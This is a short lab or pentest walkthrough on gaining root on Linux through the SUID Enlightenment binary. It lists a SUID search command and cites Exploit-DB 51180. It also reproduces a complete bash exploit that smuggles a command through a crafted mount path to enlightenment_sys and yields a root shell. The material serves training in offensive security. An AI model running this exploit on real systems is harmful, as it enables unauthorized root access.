---
icon: id-card
---

# SUID (Enlightenment) - Linux Privilege Escalation

We begin by searching for SUID files belonging to our user. To do this, execute the following command:

```bash
find / -perm -4000 2>/dev/null
```

By analyzing the output, we notice the presence of the binary **enlightenment**.

<figure><img src="../../.gitbook/assets/image (769).png" alt=""><figcaption></figcaption></figure>

We're exploring the vulnerabilities associated with this binary. After some research, we identify an applicable exploit for version **0.25.4**.

{% embed url="https://www.exploit-db.com/exploits/51180" %}

<figure><img src="../../.gitbook/assets/image (770).png" alt=""><figcaption></figcaption></figure>

However, by checking the current version of Enlightenment installed on the system, we find that this is the older version **0.23.1**.

<figure><img src="../../.gitbook/assets/image (771).png" alt=""><figcaption></figcaption></figure>

We test the following exploit to exploit vulnerability:

```bash
#!/usr/bin/bash

file="/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys"
mkdir -p /tmp/net
mkdir -p "/dev/../tmp/;/tmp/exploit"
echo "/bin/sh" > /tmp/exploit
chmod a+x /tmp/exploit
${file} /bin/mount -o noexec,nosuid,utf8,nodev,iocharset=utf8,utf8=0,utf8=1,uid=$(id -u), "/dev/../tmp/;/tmp/exploit" /tmp///net
rm -rf /tmp/exploit
rm -rf /tmp/net
```

```bash
./exploit.sh
```

After performing the exploit, we get a shell with root privileges.

<figure><img src="../../.gitbook/assets/image (772).png" alt=""><figcaption></figcaption></figure>
